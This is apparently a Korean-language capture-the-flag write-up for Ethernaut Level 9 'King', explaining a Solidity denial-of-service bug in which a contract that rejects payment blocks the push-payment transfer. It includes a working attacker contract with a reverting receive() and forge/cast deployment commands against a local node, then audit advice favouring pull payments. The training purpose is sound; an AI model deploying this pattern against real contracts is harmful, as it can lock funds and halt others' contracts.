# Ethernaut Level 9: King

> 한 줄 요약: **받는 쪽이 돈을 거부하면 함수 전체가 멈춘다 (DoS).** Puppy Raffle의 "당첨자가 상금을 거부하면 추첨이 막힌다"와 같은 패턴.

## 목표
왕이 된 뒤, 레벨이 왕 자리를 되찾지 못하게 막기

## 코드 (핵심)
```solidity
receive() external payable {
    require(msg.value >= prize || msg.sender == owner);
    payable(king).transfer(msg.value);   // 이전 왕이 거부하면 여기서 전체 revert
    king = msg.sender;
    prize = msg.value;
}
```

## 생각 순서
1. 왕이 바뀌려면 **이전 왕에게 송금이 성공**해야 한다.
2. 이전 왕이 돈을 거부하는 컨트랙트면 → `transfer` 실패 → 아래 두 줄은 실행 안 됨 → 왕이 그대로.
3. 왕이 될 때는 `transfer`가 아니라 `call`: King의 `receive`가 storage를 두 번 써서 2300 가스로는 부족.

| 방법 | 실패하면 |
|---|---|
| `transfer` | 트랜잭션 전체 revert |
| `send` | false만 반환, 계속 진행 |
| `call` | (bool, data) 반환, 계속 진행 |

## 풀이
```solidity
contract KingAttacker {
    constructor(address payable target) payable {
        (bool ok, ) = target.call{value: msg.value}("");
        require(ok, "become king failed");
    }
    receive() external payable { revert(); }
}
```
```bash
cast call <인스턴스> "prize()(uint256)" --rpc-url http://127.0.0.1:8545
forge create src/KingAttacker.sol:KingAttacker --rpc-url http://127.0.0.1:8545 --unlocked --from 0xf39F...2266 --value <prize> --broadcast --constructor-args <인스턴스>
```
- PoC 확인 3가지: 내가 왕이 됨 / owner의 되찾기가 실패(`assertFalse(ok)`) / 그 뒤에도 내가 왕

## 헷갈렸던 것
- 되찾기가 막히는 곳은 `require`가 아니라 그다음 줄 `transfer`. owner는 `require`를 통과한다.
- 테스트 함수 안의 `msg.value`는 0. 보내는 쪽이 금액(`prize`)을 정해야 한다.
- Submit 트랜잭션 자체는 성공한다: 레벨이 저수준 `call`을 쓰면 안쪽만 revert되고 `false`가 돌아올 뿐이다.

## 감사 체크
- 남에게 돈을 보내는 줄: "받는 쪽이 거부하면 이 함수가 통째로 막히나?"
- 수정: 직접 보내지 말고 장부에 적어 두고 각자 찾아가게 (**pull payment**)
